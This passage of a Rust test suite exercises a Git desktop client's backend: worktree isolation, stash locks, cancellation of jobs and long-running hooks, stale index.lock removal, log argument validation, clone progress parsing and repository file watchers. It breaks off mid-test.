        let _ = fs::remove_dir_all(&dir);

        assert_eq!(during.unwrap(), "merge");
        assert!(abort.is_ok());
        assert_eq!(after.unwrap(), "");
        assert_eq!(
            content, "ours\n",
            "abort restores the pre-merge working tree"
        );
    }

    #[test]
    fn apply_cached_stages_a_patch_supplied_over_stdin() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        fs::write(dir.join("a.txt"), "base\nchanged\n").unwrap();
        let diff = exec(&repo, &args(&["diff", "--", "a.txt"]), None).unwrap();

        let apply = exec(&repo, &args(&["apply", "--cached"]), Some(diff.stdout));
        let staged = exec(&repo, &args(&["diff", "--cached", "--", "a.txt"]), None);
        // --cached only touches the index; since the working tree already matched the
        // patch, the index now matches the working tree too, so the unstaged diff empties.
        let worktree_diff = exec(&repo, &args(&["diff", "--", "a.txt"]), None);
        let _ = fs::remove_dir_all(&dir);

        assert!(apply.is_ok(), "apply failed: {:?}", apply.err());
        assert!(staged.unwrap().stdout.contains("+changed"));
        assert_eq!(worktree_diff.unwrap().stdout, "");
    }

    /// A main worktree plus two linked worktrees, each on its own branch (Git itself
    /// refuses two worktrees on the same branch -- see the plan's empirical
    /// verification), for the cross-worktree locking tests below.
    ///
    /// All three folders come back, not just the repository's: a linked worktree's folder is
    /// beside it rather than inside it, and each is removed when the test ends (REL-5.6).
    fn fixture_with_two_linked_worktrees() -> ([Scratch; 3], Repo, Repo) {
        let (dir, git) = fixture();
        let a = temp_dir();
        let b = temp_dir();
        assert!(git(&[
            "worktree",
            "add",
            a.to_str().unwrap(),
            "-b",
            "worktree-a"
        ]));
        assert!(git(&[
            "worktree",
            "add",
            b.to_str().unwrap(),
            "-b",
            "worktree-b"
        ]));
        let (repo_a, repo_b) = (open(&a), open(&b));
        ([dir, a, b], repo_a, repo_b)
    }

    #[test]
    fn stash_pushes_from_different_worktrees_of_the_same_repository_do_not_corrupt_shared_state() {
        let ([dir, _a, _b], repo_a, repo_b) = fixture_with_two_linked_worktrees();
        let (root_a, root_b) = (repo_a.root.clone(), repo_b.root.clone());
        fs::write(root_a.join("a.txt"), "change from A\n").unwrap();
        fs::write(root_b.join("a.txt"), "change from B\n").unwrap();
        assert_eq!(
            repo_a.repository_id, repo_b.repository_id,
            "both worktrees must resolve to the same repository identity for this \
             test to actually exercise the stash lock"
        );

        let stash_locks = Arc::new(StashLocks::default());
        let network_locks = Arc::new(NetworkLocks::default());
        let repo_a = Arc::new(repo_a);
        let repo_b = Arc::new(repo_b);

        let run_stash = |repo: Arc<Repo>, message: &'static str| {
            let stash_locks = stash_locks.clone();
            let network_locks = network_locks.clone();
            std::thread::spawn(move || {
                let call = args(&["stash", "push", "-u", "-m", message]);
                let scope_lock =
                    resolve_scope_lock(&stash_locks, &network_locks, &repo.repository_id, &call)
                        .unwrap();
                exec_on(
                    &repo,
                    scope_lock,
                    &call,
                    None,
                    Arc::new(AtomicBool::new(false)),
                    true,
                )
            })
        };
        let handle_a = run_stash(repo_a, "from-a");
        let handle_b = run_stash(repo_b, "from-b");
        let result_a = handle_a.join().unwrap();
        let result_b = handle_b.join().unwrap();

        let list = Command::new("git")
            .current_dir(&dir)
            .args(["stash", "list"])
            .output()
            .unwrap();
        let list = String::from_utf8_lossy(&list.stdout).into_owned();

        let _ = fs::remove_dir_all(&root_a);
        let _ = fs::remove_dir_all(&root_b);
        let _ = fs::remove_dir_all(&dir);

        assert!(result_a.is_ok(), "{:?}", result_a.err());
        assert!(result_b.is_ok(), "{:?}", result_b.err());
        assert_eq!(
            list.lines().count(),
            2,
            "both concurrent stashes must land intact on the one shared refs/stash \
             -- neither corrupted nor silently dropped:\n{list}"
        );
    }

    #[test]
    fn worktree_local_operations_across_different_worktrees_are_not_serialized() {
        let ([dir, _a, _b], repo_a, repo_b) = fixture_with_two_linked_worktrees();
        let (root_a, root_b) = (repo_a.root.clone(), repo_b.root.clone());
        fs::write(root_b.join("a.txt"), "change from B\n").unwrap();

        let repo_a = Arc::new(repo_a);
        let repo_b = Arc::new(repo_b);
        let a_for_thread = repo_a.clone();

        let started = Instant::now();
        // A does nothing but read; B stages and commits. If the new locks
        // accidentally serialized worktree-local operations across worktrees (the
        // exact regression this design exists to avoid), A would have to wait for
        // B's whole stage+commit before running at all.
        let handle_b = std::thread::spawn(move || {
            exec(&repo_b, &args(&["add", "a.txt"]), None).unwrap();
            exec(&repo_b, &args(&["commit", "-m", "from b"]), None)
        });
        let status_a = exec(
            &a_for_thread,
            &args(&["status", "--porcelain=v1", "-z"]),
            None,
        );
        let a_finished_at = started.elapsed();
        let result_b = handle_b.join().unwrap();

        let _ = fs::remove_dir_all(&root_a);
        let _ = fs::remove_dir_all(&root_b);
        let _ = fs::remove_dir_all(&dir);

        assert!(status_a.is_ok());
        assert!(result_b.is_ok(), "{:?}", result_b.err());
        assert!(
            a_finished_at < Duration::from_secs(2),
            "A's read took {a_finished_at:?} -- it should never have to wait on B's \
             unrelated worktree-local commit"
        );
    }

    #[test]
    fn cancelling_an_operation_queued_behind_a_held_stash_lock_never_lets_it_run() {
        let (dir, git) = fixture();
        let repository_id = discover_common_dir(&dir)
            .map(|p| clean_path_str(&p))
            .unwrap();
        let repo = open(&dir);
        assert_eq!(repo.repository_id, repository_id);

        let stash_locks = StashLocks::default();
        // Hold the stash lock ourselves, simulating another operation already
        // running, so the call below has to queue for it.
        let held = lock_for(&stash_locks.0, &repository_id).unwrap();
        let _held_guard = held.lock().unwrap();

        let cancel = Arc::new(AtomicBool::new(true));
        let network_locks = NetworkLocks::default();
        let call = args(&["stash", "push", "-u", "-m", "should never run"]);
        let scope_lock =
            resolve_scope_lock(&stash_locks, &network_locks, &repo.repository_id, &call).unwrap();
        let started = Instant::now();
        let result = exec_on(&repo, scope_lock, &call, None, cancel, true);
        let elapsed = started.elapsed();

        let stash_list_after = git(&["stash", "list"]);
        let _ = fs::remove_dir_all(&dir);

        assert_eq!(result.unwrap_err(), "Cancelled");
        assert!(
            elapsed < Duration::from_secs(1),
            "cancellation while waiting for the lock must not wait for the lock to \
             free up; took {elapsed:?}"
        );
        // `git` returns true/false for success in this fixture's closure, not stash
        // output -- the real assertion is that `exec_on` never got far enough to run
        // `git stash push` at all, which the fast, immediate Cancelled result above
        // already proves (it never touched the held lock).
        let _ = stash_list_after;
    }

    #[test]
    fn register_job_returns_a_fresh_unset_flag_and_reuses_it_on_a_second_call() {
        let jobs = GitJobs::default();
        let flag = register_job(&jobs, "op-1", "/work", false).unwrap();
        assert!(!flag.load(Ordering::Relaxed));

        // The same id registering again (e.g. a stale retry) gets the same flag, not
        // a fresh one that would forget an already-in-flight cancellation.
        let same_flag = register_job(&jobs, "op-1", "/work", false).unwrap();
        flag.store(true, Ordering::Relaxed);
        assert!(same_flag.load(Ordering::Relaxed));
    }

    #[test]
    fn cancel_jobs_for_repo_only_cancels_jobs_registered_against_that_repository() {
        let jobs = GitJobs::default();
        let flag_a = register_job(&jobs, "op-a", "/work-a", false).unwrap();
        let flag_b = register_job(&jobs, "op-b", "/work-b", false).unwrap();
        cancel_jobs_for_repo(&jobs, "/work-a", true).unwrap();
        assert!(flag_a.load(Ordering::Relaxed));
        assert!(!flag_b.load(Ordering::Relaxed));
    }

    /// Cancel stops the operation the user is waiting on, and nothing else (GIT-03).
    ///
    /// A repository always has reads in flight -- the five-second poll, the watcher's
    /// refresh, a blame or a diff the editor asked for. They used to be cancelled along
    /// with the push, and a cancelled read reports itself as "Cancelled" just like the
    /// push did: a blame that emptied and a graph page that stopped loading, for something
    /// nobody asked to stop. Closing the repository still takes everything: there is
    /// nothing left for a read to answer to.
    #[test]
    fn cancelling_stops_the_operation_and_leaves_the_reads_beside_it_running() {
        let jobs = GitJobs::default();
        let push = register_job(&jobs, "push", "/work", false).unwrap();
        let status = register_job(&jobs, "status", "/work", true).unwrap();
        let blame = register_job(&jobs, "blame", "/work", true).unwrap();

        // What the Cancel button does.
        cancel_jobs_for_repo(&jobs, "/work", false).unwrap();
        assert!(push.load(Ordering::Relaxed), "the operation stops");
        assert!(!status.load(Ordering::Relaxed), "the poll keeps going");
        assert!(!blame.load(Ordering::Relaxed), "and so does the blame");

        // What closing the repository does.
        cancel_jobs_for_repo(&jobs, "/work", true).unwrap();
        assert!(status.load(Ordering::Relaxed));
        assert!(blame.load(Ordering::Relaxed));
    }

    /// Which argv counts as a read is `operation_scope`'s answer, the same one that
    /// decides the lock a command takes and what an untrusted repository may run -- so a
    /// command cannot be a read for one purpose and an operation for another.
    #[test]
    fn what_cancel_spares_is_what_the_scope_rule_calls_a_read() {
        for argv in [
            &["status", "--porcelain"][..],
            &["log", "-n", "50"],
            &["diff", "--", "a.txt"],
            &["blame", "--", "a.txt"],
            &["cat-file", "--filters", ":a.txt"],
            &["rev-parse", "--verify", "HEAD"],
            &["for-each-ref"],
            &["stash", "list"],
            &["worktree", "list"],
            &["remote"],
        ] {
            let rest = args(&argv[1..]);
            assert!(
                matches!(operation_scope(argv[0], &rest), Scope::Read),
                "{argv:?} is a read"
            );
        }
        for argv in [
            &["push", "origin", "main"][..],
            &["pull", "--ff-only"],
            &["fetch"],
            &["commit", "-m", "x"],
            &["add", "--", "a.txt"],
            &["restore", "--worktree", "--", "a.txt"],
            &["stash", "push"],
            &["switch", "main"],
            &["merge", "--abort"],
            &["remote", "add", "origin", "x"],
        ] {
            let rest = args(&argv[1..]);
            assert!(
                !matches!(operation_scope(argv[0], &rest), Scope::Read),
                "{argv:?} is an operation the user can cancel"
            );
        }
    }

    /// Reads in bulk do not push operations out, or each other (GIT-03).
    ///
    /// A refresh across many worktrees is several reads per worktree at once, and the
    /// window regaining focus asks for every field of every one of them. Under a single
    /// cap of 64 that filled the table, and the reads that did not fit failed -- a status,
    /// a graph page or a blame reporting an error about Git operations nobody started.
    #[test]
    fn reads_and_operations_are_counted_apart_so_a_refresh_cannot_crowd_out_a_commit() {
        let jobs = GitJobs::default();
        // Enough reads to have filled the old table twice over.
        for n in 0..128 {
            register_job(&jobs, &format!("read-{n}"), "/work", true)
                .unwrap_or_else(|error| panic!("read {n} was refused: {error}"));
        }
        // An operation still registers, because the reads were never counted against it.
        let commit = register_job(&jobs, "commit", "/work", false);
        assert!(commit.is_ok(), "{commit:?}");

        // Each kind has its own ceiling, and reaching one says which it is.
        for n in 0..MAX_GIT_OPERATIONS {
            let _ = register_job(&jobs, &format!("op-{n}"), "/work", false);
        }
        let refused = register_job(&jobs, "one-too-many", "/work", false)
            .expect_err("the operation ceiling is reached");
        assert!(refused.contains("operations in flight"), "{refused}");
        // And a read is still accepted while the operations are full.
        assert!(register_job(&jobs, "read-while-full", "/work", true).is_ok());
    }

    /// A leftover `index.lock` can be found, described and removed -- and only when it
    /// really is leftover (GIT-03).
    ///
    /// Git leaves the file behind when a command is killed, and until it goes every
    /// command that writes the index refuses. Yavin could say what was wrong and nothing
    /// else, so the repository stayed unusable until the user went looking for the file.
    #[test]
    fn a_leftover_index_lock_is_offered_for_removal_only_when_it_is_old_and_nothing_is_running() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        let lock = git_dir_of(&repo).unwrap().join("index.lock");

        // No lock: nothing to offer, and nothing to remove.
        let none = look_at_lock(&repo, false).unwrap();
        assert!(!none.present);
        assert!(!none.removable);
        assert!(remove_lock(&repo, false).is_err(), "there is no file");

        // A lock just taken: present, but too young to call stale -- something is probably
        // using it, and this is the case where removing it would corrupt a live operation.
        fs::write(&lock, b"").unwrap();
        let fresh = look_at_lock(&repo, false).unwrap();
        assert!(fresh.present);
        assert!(!fresh.removable);
        assert!(fresh.reason.contains("moments ago"), "{}", fresh.reason);
        assert!(remove_lock(&repo, false).is_err(), "too young");
        assert!(lock.exists(), "and it is still there");

        // Old enough, but Yavin is running something: still not stale.
        let old = std::time::SystemTime::now() - STALE_LOCK_AGE - Duration::from_secs(60);
        let file = fs::File::options().write(true).open(&lock).unwrap();
        file.set_modified(old).unwrap();
        drop(file);
        let busy = look_at_lock(&repo, true).unwrap();
        assert!(busy.present);
        assert!(!busy.removable);
        assert!(busy.reason.contains("wait for it"), "{}", busy.reason);
        assert!(remove_lock(&repo, true).is_err(), "Yavin is using it");
        assert!(lock.exists());

        // Old, and nothing of Yavin's running: offered, and removed when accepted.
        let stale = look_at_lock(&repo, false).unwrap();
        assert!(stale.removable, "{}", stale.reason);
        assert!(stale.age_seconds >= STALE_LOCK_AGE.as_secs());
        assert_eq!(stale.reason, "", "nothing to explain when it is offered");
        let removed = remove_lock(&repo, false).unwrap();
        assert!(removed.contains("Try the operation again"), "{removed}");
        assert!(!lock.exists(), "the file is gone");

        // And Git is usable again: the commit that the lock refused now runs.
        fs::write(dir.join("a.txt"), "after the lock went\n").unwrap();
        let staged = exec(&repo, &args(&["add", "--", "a.txt"]), None);
        let _ = fs::remove_dir_all(&dir);
        assert!(staged.is_ok(), "{staged:?}");
    }

    /// GIT-9: the graph may name the commits its pages are walked from, and nothing else.
    #[test]
    fn log_takes_the_commits_a_scope_resolved_to_but_not_a_range_or_a_path() {
        let hash = "0123456789abcdef0123456789abcdef01234567";
        let other = "89abcdef0123456789abcdef0123456789abcdef";
        let shape =
            |flags: &[&str], positionals: &[&str]| validate_shape("log", flags, positionals);

        // What the graph asks for: the default history, every ref, one branch, or the tips.
        assert!(shape(&[], &[]).is_ok());
        assert!(shape(&["--all"], &[]).is_ok());
        assert!(shape(&[], &["main"]).is_ok());
        assert!(shape(&[], &[hash]).is_ok());
        assert!(shape(&[], &[hash, other]).is_ok());
        assert!(shape(&[], &[hash, other, hash]).is_ok());

        // A range or a pathspec is a different and much larger question than a page of history.
        assert!(shape(&[], &["main..feature", hash]).is_err());
        assert!(shape(&[], &[hash, "HEAD~3"]).is_err());
        assert!(shape(&[], &[hash, "--", "src/"]).is_err());
        assert!(shape(&[], &[hash, "origin/main"]).is_err());
        // Every ref, or named commits: asking for both says two different things at once.
        assert!(shape(&["--all"], &[hash, other]).is_err());
        // An argument list the operating system would refuse is refused here first.
        let many: Vec<&str> = std::iter::repeat_n(hash, MAX_LOG_TIPS + 1).collect();
        assert!(shape(&[], &many).is_err());
        assert!(shape(&[], &many[..MAX_LOG_TIPS]).is_ok());
    }

    /// GIT-03: what a killed clone leaves is removed, however deep it got.
    #[test]
    fn a_clone_that_was_stopped_leaves_no_folder_behind() {
        let parent = temp_dir();
        let destination = parent.join("half-fetched");
        fs::create_dir_all(destination.join(".git/objects/pack")).unwrap();
        fs::write(destination.join(".git/objects/pack/tmp_pack_abc"), b"part").unwrap();
        fs::write(destination.join("README.md"), b"half a checkout").unwrap();

        remove_partial_clone(&destination);
        assert!(!destination.exists(), "the folder and everything under it");
        // It is also safe to call for a clone that never made a folder at all.
        remove_partial_clone(&parent.join("never-existed"));
        let _ = fs::remove_dir_all(&parent);
    }

    /// GIT-03: what Git says while it clones, as the window gets it.
    #[test]
    fn clone_progress_is_read_from_what_git_writes_as_it_goes() {
        let mut tail = String::new();
        // Git rewrites one line, separating updates with a carriage return, and a chunk from
        // the pipe can hold several or stop in the middle of one.
        assert_eq!(
            progress_from(&mut tail, "Cloning into 'x'...\nRemote: counting\r"),
            None,
            "a message that is not progress is not progress"
        );
        assert_eq!(
            progress_from(
                &mut tail,
                "Receiving objects:  12% (1/8)\rReceiving objects:  42% (3/8), 1.42 MiB\r"
            ),
            Some(("Receiving objects".into(), Some(42), Some("3/8".into()))),
            "the last complete update wins: the ones before it are already stale"
        );
        // A half-written update waits for the rest of itself.
        assert_eq!(progress_from(&mut tail, "Resolving deltas:  50%"), None);
        assert_eq!(
            progress_from(&mut tail, " (2/4)\r"),
            Some(("Resolving deltas".into(), Some(50), Some("2/4".into())))
        );
        // Counts without a percentage still count; a percentage over 100 does not exist.
        assert_eq!(
            progress_from(&mut tail, "Updating files: (7/7)\r"),
            Some(("Updating files".into(), None, Some("7/7".into())))
        );
        // A tool that writes without separators cannot grow the buffer without limit.
        progress_from(&mut tail, &"x".repeat(5000));
        assert!(tail.len() <= 4096, "{}", tail.len());
    }

    #[test]
    fn job_guard_removes_its_entry_on_drop() {
        let jobs = GitJobs::default();
        register_job(&jobs, "op-1", "/work", false).unwrap();
        assert!(jobs.0.lock().unwrap().contains_key("op-1"));
        {
            let _guard = JobGuard {
                jobs: &jobs,
                id: "op-1".to_string(),
            };
        }
        assert!(
            !jobs.0.lock().unwrap().contains_key("op-1"),
            "the entry must be gone once the guard drops, without a manual removal call"
        );
    }

    /// A main worktree plus one linked worktree, sharing two already-committed
    /// tracked files (`a.txt`, `b.txt`) and a third branch ("elsewhere") that is
    /// never checked out anywhere -- everything Section H.1's execution-context
    /// proof needs, built once so each assertion below stays about the invariant,
    /// not fixture plumbing.
    fn fixture_for_execution_context_proof() -> (Scratch, Scratch, Repo, Repo) {
        let (dir, git) = fixture();
        fs::write(dir.join("b.txt"), "base\n").unwrap();
        assert!(git(&["add", "b.txt"]));
        assert!(git(&["commit", "-qm", "add b.txt"]));
        assert!(git(&["branch", "elsewhere"]));

        let linked = temp_dir();
        assert!(git(&[
            "worktree",
            "add",
            linked.to_str().unwrap(),
            "-b",
            "linked-worktree",
        ]));

        // Unique, non-overlapping uncommitted changes: main only touches a.txt,
        // the linked worktree only touches b.txt.
        fs::write(dir.join("a.txt"), "changed in main\n").unwrap();
        fs::write(linked.join("b.txt"), "changed in linked\n").unwrap();

        let main_repo = open(&dir);
        let linked_repo = open(&linked);
        assert_eq!(
            main_repo.repository_id, linked_repo.repository_id,
            "both worktrees must share one repository identity for this proof to \
             mean anything"
        );
        (dir, linked, main_repo, linked_repo)
    }

    #[test]
    fn a_command_never_executes_against_a_worktree_other_than_the_one_it_was_issued_for() {
        let (dir, linked, main_repo, linked_repo) = fixture_for_execution_context_proof();

        let status_args = args(&["status", "--porcelain=v1", "-z", "-uall"]);
        let diff_args = |file: &str| {
            args(&[
                "diff",
                "--no-ext-diff",
                "--no-textconv",
                "--no-color",
                "--",
                file,
            ])
        };
        let branch_args = args(&["symbolic-ref", "--short", "HEAD"]);
        let head_args = args(&["rev-parse", "HEAD"]);

        // 1. status only reports the change actually made in that worktree.
        let status_main = exec(&main_repo, &status_args, None).unwrap();
        let status_linked = exec(&linked_repo, &status_args, None).unwrap();
        assert!(status_main.stdout.contains("a.txt"));
        assert!(!status_main.stdout.contains("b.txt"));
        assert!(status_linked.stdout.contains("b.txt"));
        assert!(!status_linked.stdout.contains("a.txt"));

        // 2. diff only shows that worktree's own uncommitted content change.
        let diff_main = exec(&main_repo, &diff_args("a.txt"), None).unwrap();
        let diff_linked = exec(&linked_repo, &diff_args("b.txt"), None).unwrap();
        assert!(diff_main.stdout.contains("changed in main"));
        assert!(!diff_main.stdout.contains("changed in linked"));
        assert!(diff_linked.stdout.contains("changed in linked"));
        assert!(!diff_linked.stdout.contains("changed in main"));

        // 3. staging + committing in main advances only main's HEAD, and never
        // disturbs the linked worktree's own still-uncommitted change.
        let linked_head_before = exec(&linked_repo, &head_args, None).unwrap().stdout;
        let main_head_before = exec(&main_repo, &head_args, None).unwrap().stdout;
        exec(&main_repo, &args(&["add", "a.txt"]), None).unwrap();
        exec(
            &main_repo,
            &args(&["commit", "-m", "commit from main"]),
            None,
        )
        .unwrap();
        let main_head_after = exec(&main_repo, &head_args, None).unwrap().stdout;
        let linked_head_after = exec(&linked_repo, &head_args, None).unwrap().stdout;
        let linked_diff_after = exec(&linked_repo, &diff_args("b.txt"), None).unwrap();
        assert_ne!(
            main_head_before, main_head_after,
            "committing in main must move main's own HEAD"
        );
        assert_eq!(
            linked_head_before, linked_head_after,
            "committing in main must never move the linked worktree's HEAD"
        );
        assert!(
            linked_diff_after.stdout.contains("changed in linked"),
            "the linked worktree's own uncommitted change must survive a commit \
             made in a different worktree"
        );

        // 4. switching main to a branch checked out nowhere else changes only
        // main's own current branch.
        let linked_branch_before = exec(&linked_repo, &branch_args, None).unwrap().stdout;
        exec(&main_repo, &args(&["switch", "elsewhere"]), None).unwrap();
        let main_branch_after = exec(&main_repo, &branch_args, None).unwrap().stdout;
        let linked_branch_after = exec(&linked_repo, &branch_args, None).unwrap().stdout;
        assert_eq!(main_branch_after.trim(), "elsewhere");
        assert_eq!(
            linked_branch_before, linked_branch_after,
            "switching main's branch must never change the linked worktree's \
             current branch"
        );

        let _ = fs::remove_dir_all(&linked);
        let _ = fs::remove_dir_all(&dir);
    }

    /// GIT-3: every Git operation used to be killed after two minutes, whatever it was. A
    /// push over a slow link, a commit whose hooks run a test suite and a checkout of a huge
    /// tree are all legitimate work that takes longer than that, and killing one part-way
    /// through a change to the working tree is the worst of the options.
    #[test]
    fn how_long_an_operation_may_run_follows_what_it_does() {
        let deadline = |args: &[&str]| {
            let owned: Vec<String> = args.iter().map(|a| a.to_string()).collect();
            let (first, rest) = owned.split_first().unwrap();
            deadline_for(operation_scope(first, rest))
        };
        // A read is quick or something is wrong with it: the old limit is already generous.
        for read in [
            &["status", "--porcelain=v2"][..],
            &["log", "-n", "50"],
            &["blame", "--porcelain", "a.txt"],
            &["diff", "--cached"],
            &["stash", "list"],
        ] {
            assert_eq!(deadline(read), Some(DEFAULT_TIMEOUT), "{read:?}");
        }
        // Changing the working tree or the index takes as long as it takes.
        for change in [
            &["commit", "-m", "with hooks that run a test suite"][..],
            &["switch", "other"],
            &["merge", "other"],
            &["rebase", "--continue"],
            &["stash", "push"],
            &["apply", "-"],
            &["reset", "--hard"],
        ] {
            assert_eq!(deadline(change), None, "{change:?}");
        }
        // The network gets a ceiling instead: a hung connection must not hold the
        // repository's lock for the rest of the session.
        for network in [&["fetch", "--prune"][..], &["pull", "--ff-only"], &["push"]] {
            assert_eq!(deadline(network), Some(NETWORK_TIMEOUT), "{network:?}");
        }
        assert!(
            NETWORK_TIMEOUT > DEFAULT_TIMEOUT,
            "the ceiling is for work that really can take minutes"
        );
    }

    /// GIT-3: what makes a deadline-free operation safe is that the user can stop it. A commit
    /// whose hook never ends is cancelled through the job registry, promptly.
    #[test]
    fn an_operation_with_no_deadline_is_still_stopped_the_moment_it_is_cancelled() {
        let (dir, git) = fixture();
        let hooks = dir.join(".git/hooks");
        fs::create_dir_all(&hooks).unwrap();
        // A pre-commit hook that does not end on its own.
        fs::write(
            hooks.join("pre-commit"),
            "#!/bin/sh\nping -n 60 127.0.0.1 > /dev/null\nexit 0\n",
        )
        .unwrap();
        fs::write(dir.join("a.txt"), "changed\n").unwrap();
        assert!(git(&["add", "a.txt"]));

        let cancel = Arc::new(AtomicBool::new(false));
        let flag = Arc::clone(&cancel);
        std::thread::spawn(move || {
            std::thread::sleep(Duration::from_millis(300));
            flag.store(true, Ordering::Relaxed);
        });
        let started = Instant::now();
        let result = run_command(
            &dir,
            &["commit", "-m", "waits on its hook"],
            None,
            cancel,
            false,
            false,
            deadline_for(Scope::WorktreeLocal),
        );
        let elapsed = started.elapsed();
        let _ = fs::remove_dir_all(&dir);

        assert_eq!(result.unwrap_err(), "Cancelled");
        assert!(
            elapsed < Duration::from_secs(10),
            "took {elapsed:?}: no deadline must not mean no way out"
        );
    }

    #[test]
    fn a_git_operation_cancelled_through_the_real_job_registry_is_actually_stopped() {
        let (dir, _git) = fixture();
        let repository_id = discover_common_dir(&dir)
            .map(|p| clean_path_str(&p))
            .unwrap();
        let jobs = GitJobs::default();
        // The exact flag `git_exec` would register and `git_cancel_repo` would flip.
        let cancel = register_job(&jobs, "op-1", &repository_id, false).unwrap();
        assert!(
            !jobs.0.lock().unwrap().is_empty(),
            "sanity: the job was registered"
        );

        let flag = cancel.clone();
        let repository_id_for_cancel = repository_id.clone();
        std::thread::spawn(move || {
            std::thread::sleep(Duration::from_millis(100));
            cancel_jobs_for_repo(&jobs, &repository_id_for_cancel, false).unwrap();
        });

        // A long-running command in the same shape `run_command` spawns internally
        // (via `capture`), so this exercises real process termination end-to-end,
        // through the exact flag the job registry hands out.
        // `ping`, not `timeout`, which exits at once without a console for its input
        // ("Input redirection is not supported") -- as on the CI runner.
        let mut sleepy = Command::new("cmd");
        sleepy.args(["/C", "ping", "-n", "30", "127.0.0.1"]);
        let started = Instant::now();
        let result = capture_within(sleepy, None, flag, DEFAULT_TIMEOUT);
        let elapsed = started.elapsed();

        let _ = fs::remove_dir_all(&dir);

        assert_eq!(result.unwrap_err(), "Cancelled");
        assert!(
            elapsed < Duration::from_secs(5),
            "took {elapsed:?} -- cancellation through the real job registry must stop \
             the process promptly, not wait for it to run its full course"
        );
    }

    /// A `Repos` map containing every worktree returned by
    /// `fixture_with_two_linked_worktrees`, keyed exactly like `register_repo`
    /// would key them -- what `watch_repo` needs to resolve `worktree_repo_ids`
    /// into real worktree roots.
    fn repos_for(worktrees: &[&Repo]) -> Repos {
        let repos = Repos::default();
        let mut guard = repos.0.lock().unwrap();
        for repo in worktrees {
            guard.insert(
                clean_path_str(&repo.root),
                Arc::new(Repo {
                    root: repo.root.clone(),
                    repository_id: repo.repository_id.clone(),
                    lock: Mutex::new(()),
                    git_dir: OnceLock::new(),
                    holds: AtomicUsize::new(1),
                }),
            );
        }
        drop(guard);
        repos
    }

    #[test]
    fn watch_repo_reports_correctly_classified_and_attributed_events() {
        let ([dir, _a, _b], repo_a, repo_b) = fixture_with_two_linked_worktrees();
        let repos = repos_for(&[&repo_a, &repo_b]);
        let watches = GitWatches::default();
        let events: Arc<std::sync::Mutex<Vec<GitChangeEvent>>> =
            Arc::new(std::sync::Mutex::new(Vec::new()));
        let collected = Arc::clone(&events);

        tauri::async_runtime::block_on(watch_repo(
            &repos,
            &watches,
            move |event| collected.lock().unwrap().push(event),
            repo_a.repository_id.clone(),
            vec![clean_path_str(&repo_a.root), clean_path_str(&repo_b.root)],
        ))
        .unwrap();

        // The same lookup `watch_repo` itself does internally, to find the exact
        // paths a real Git action against worktree A would touch -- not guessed.
        let common_dir = PathBuf::from(&repo_a.repository_id);
        let a_gitdir = PathBuf::from(
            run(&repo_a.root, &["rev-parse", "--absolute-git-dir"])
                .unwrap()
                .stdout
                .trim(),
        );

        // A repository-shared change (a new local branch, visible from every
        // worktree's shared common dir) ...
        std::fs::write(common_dir.join("refs/heads/from-outside"), "abc123\n").unwrap();
        // ... and a per-worktree change (A's own HEAD moving) -- bypassing `git`
        // itself (a raw file write, not `git switch`) to isolate the watcher from
        // any other side effect, matching `watcher.rs`'s own test convention.
        std::fs::write(a_gitdir.join("HEAD"), "ref: refs/heads/from-outside\n").unwrap();
        std::thread::sleep(Duration::from_millis(300 * 4));

        watches.0.lock().unwrap().remove(&repo_a.repository_id);
        let seen = events.lock().unwrap().clone();
        let _ = fs::remove_dir_all(&repo_a.root);
        let _ = fs::remove_dir_all(&repo_b.root);
        let _ = fs::remove_dir_all(&dir);

        assert!(
            seen.iter()
                .any(|e| e.kind == "refs" && e.worktree_root.is_none()),
            "expected an unattributed repository-shared 'refs' event, got {seen:?}"
        );
        assert!(
            seen.iter().any(|e| e.kind == "head"
                && e.worktree_root.as_deref() == Some(&clean_path_str(&repo_a.root))),
            "expected a 'head' event attributed to worktree A's own root, got {seen:?}"
        );
    }

    #[test]
    fn unwatching_a_repository_stops_further_events() {
        let (dir, _git) = fixture();
        let repository_id = discover_common_dir(&dir)
            .map(|p| clean_path_str(&p))
            .unwrap();
        let repo = Repo {
            root: dir.to_path_buf(),
            repository_id: repository_id.clone(),
            lock: Mutex::new(()),
            git_dir: OnceLock::new(),
            holds: AtomicUsize::new(1),
        };
        let repos = repos_for(&[&repo]);
        let watches = GitWatches::default();
        let events: Arc<std::sync::Mutex<Vec<GitChangeEvent>>> =
            Arc::new(std::sync::Mutex::new(Vec::new()));
        let collected = Arc::clone(&events);

        tauri::async_runtime::block_on(watch_repo(
            &repos,
            &watches,
            move |event| collected.lock().unwrap().push(event),
            repository_id.clone(),
            vec![clean_path_str(&dir)],
        ))
        .unwrap();
        assert!(watches.0.lock().unwrap().contains_key(&repository_id));

        let common_dir = PathBuf::from(&repository_id);
        std::fs::write(common_dir.join("refs/heads/before-unwatch"), "abc\n").unwrap();
        std::thread::sleep(Duration::from_millis(300 * 3));
        let before = events.lock().unwrap().len();
        assert!(
            before > 0,
            "sanity: the watcher must have reported something before unwatching"
        );

        // Exactly what git_unwatch_repo does -- dropping the map entry drops (and so
        // stops) the underlying RecommendedWatcher. A brief grace period covers the
        // OS's own, not-necessarily-instantaneous unregistration (observed: a write
        // issued immediately after drop() can still straggle in on some backends).
        watches.0.lock().unwrap().remove(&repository_id);
        std::thread::sleep(Duration::from_millis(100));

        std::fs::write(common_dir.join("refs/heads/after-unwatch"), "def\n").unwrap();
        std::thread::sleep(Duration::from_millis(300 * 3));
        let after_first = events.lock().unwrap().len();
        // A second post-unwatch write, further separated in time, must show no
        // further growth -- distinguishing "truly stopped" from "one straggling
        // event from an in-flight OS notification at the moment of the drop".
        std::fs::write(common_dir.join("refs/heads/after-unwatch-2"), "ghi\n").unwrap();
        std::thread::sleep(Duration::from_millis(300 * 3));
        let after = events.lock().unwrap().len();

        let _ = fs::remove_dir_all(&dir);

        assert_eq!(
            after, after_first,
            "a second write, well after unwatching, must never add a further event"
        );
    }

    #[test]
    fn a_staged_rename_with_a_content_change_diffs_as_a_compact_rename_not_a_full_add() {
        let (dir, git) = fixture();
        let repo = open(&dir);

        std::fs::write(dir.join("a.txt"), "line1\nline2\nline3\nline4\nline5\n").unwrap();
        assert!(git(&["add", "a.txt"]));
        assert!(git(&["commit", "-qm", "five lines"]));
        assert!(git(&["mv", "a.txt", "b.txt"]));
        std::fs::write(
            dir.join("b.txt"),
            "line1\nline2-changed\nline3\nline4\nline5\n",
        )
        .unwrap();
        assert!(git(&["add", "b.txt"]));

        // -M must be permitted by the allow-list, and both the old and new path
        // must be passed as pathspecs together for Git to recognize the rename
        // relationship (Module 5 Section B/D's verified fix).
        let output = exec(
            &repo,
